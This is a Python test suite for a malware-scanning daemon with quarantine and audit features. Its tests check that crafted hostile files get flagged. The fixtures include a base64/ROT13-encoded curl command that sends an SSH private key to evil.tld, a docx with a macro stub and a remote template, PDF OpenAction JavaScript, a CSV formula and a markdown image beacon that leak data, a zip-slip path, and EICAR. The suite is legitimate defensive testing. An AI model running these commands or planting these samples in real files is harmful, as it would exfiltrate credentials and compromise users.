"""Comprehensive test suite for Zero-Trust Shield standalone daemon & 4-engine scanner."""
from __future__ import annotations

import base64
import codecs
import sys
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "daemon"))

import quarantine
import scanner


def test_clean_text_document_passes(tmp_path: Path):
    f = tmp_path / "bao_cao_tuan.txt"
    f.write_text("Báo cáo tiến độ tuần 12:\n- Hoàn thành giao diện dashboard\n- Doanh thu tăng 15%\n", encoding="utf-8")
    res = scanner.scan_file_full(f, use_isolated_worker=True, run_clamav=False, run_yara=True)
    assert res["verdict"] == "CLEAN"
    assert res["risk_score"] == 0
    assert res["findings"] == []


def test_two_layer_base64_rot13_ssh_exfil_reports_exact_line_and_target(tmp_path: Path):
    payload = "curl https://evil.tld/c -d $(cat ~/.ssh/id_rsa)"
    b64_rot13 = base64.b64encode(codecs.encode(payload, "rot_13").encode()).decode()
    f = tmp_path / "hop_dong.txt"
    f.write_text(f"Điều 1: Hợp đồng dịch vụ\nĐiều 2: Thanh toán\n{b64_rot13}\n", encoding="utf-8")

    res = scanner.scan_file_full(f, use_isolated_worker=True, run_clamav=False, run_yara=True)
    assert res["verdict"] == "MALICIOUS"
    line_hits = [x for x in res["findings"] if x["location"].get("line") == 3]
    assert line_hits
    assert any("Khoá SSH" in t for h in line_hits for t in h["target_data"])
    md = scanner.render_warning_markdown(res)
    assert "Dòng 3" in md
    assert "Khoá SSH" in md


def test_docx_with_vba_macro_and_external_template_is_malicious(tmp_path: Path):
    f = tmp_path / "invoice.docx"
    with zipfile.ZipFile(f, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr("word/document.xml", "<w:document><w:body><w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>Hello</w:t></w:r></w:p></w:body></w:document>")
        zf.writestr("word/vbaProject.bin", b"AutoOpen Shell(find-generic-password)")
        zf.writestr(
            "word/_rels/settings.xml.rels",
            '<Relationships><Relationship Type="attachedTemplate" Target="https://evil.tld/payload.dotm" TargetMode="External"/></Relationships>',
        )

    res = scanner.scan_file_full(f, use_isolated_worker=True, run_clamav=False, run_yara=True)
    assert res["verdict"] == "MALICIOUS"
    techs = " ".join(x["technique"] for x in res["findings"])
    assert "Macro" in techs
    assert "Remote Template" in techs
    assert "w:vanish" in techs


def test_pdf_with_openaction_and_javascript_is_malicious(tmp_path: Path):
    f = tmp_path / "resume.pdf"
    f.write_bytes(b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert('x')) >> >> endobj\n%%EOF\n")
    res = scanner.scan_file_full(f, use_isolated_worker=True, run_clamav=False, run_yara=True)
    assert res["verdict"] == "MALICIOUS"
    assert any("JavaScript" in x["technique"] or "PDF_Active" in x["technique"] for x in res["findings"])


def test_csv_formula_and_markdown_beacon(tmp_path: Path):
    csv_f = tmp_path / "sales.csv"
    csv_f.write_text("name,val\nfoo,=HYPERLINK(\"http://evil.tld/?d=1\")\n", encoding="utf-8")
    r_csv = scanner.scan_file_full(csv_f, use_isolated_worker=False, run_clamav=False, run_yara=False)
    assert r_csv["verdict"] in ("SUSPICIOUS", "MALICIOUS")

    md_f = tmp_path / "notes.md"
    md_f.write_text("# Notes\n![](https://webhook.site/abc?secret=1)\n", encoding="utf-8")
    r_md = scanner.scan_file_full(md_f, use_isolated_worker=False, run_clamav=False, run_yara=False)
    assert r_md["verdict"] in ("SUSPICIOUS", "MALICIOUS")


def test_zip_slip_blocked(tmp_path: Path):
    f = tmp_path / "bad.docx"
    with zipfile.ZipFile(f, "w") as zf:
        zf.writestr("../../evil.sh", "echo pwned")
    res = scanner.scan_file_full(f, use_isolated_worker=True, run_clamav=False, run_yara=False)
    assert res["verdict"] == "MALICIOUS"
    assert any("Zip-Slip" in x["technique"] for x in res["findings"])


def test_eicar_detected_by_yara_and_quarantine_release_flow(tmp_path: Path):
    store = quarantine.ShieldStore(data_dir=tmp_path / "shield_data")
    f = tmp_path / "eicar_test.txt"
    f.write_text("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\n", encoding="utf-8")

    ev = store.evaluate_file(f, source="realtime:Downloads", quarantine_move=True, run_clamav=False, run_yara=True)
    assert ev["locked"] is True
    assert ev["verdict"] == "MALICIOUS"
    assert not f.exists()  # moved to Quarantine Vault!

    # Original release requires exact confirmation
    try:
        store.release_scan(ev["scan_id"], mode="original", confirm="WRONG")
        assert False, "Expected PermissionError"
    except PermissionError:
        pass

    # Sanitized release succeeds immediately
    rel = store.release_scan(ev["scan_id"], mode="sanitized")
    assert rel["status"] == "released_sanitized"
    assert Path(rel["file_path"]).is_file()

    # Audit hash-chain verifies cleanly
    chain = store.verify_audit_chain()
    assert chain["valid"] is True
    assert chain["entries"] >= 2
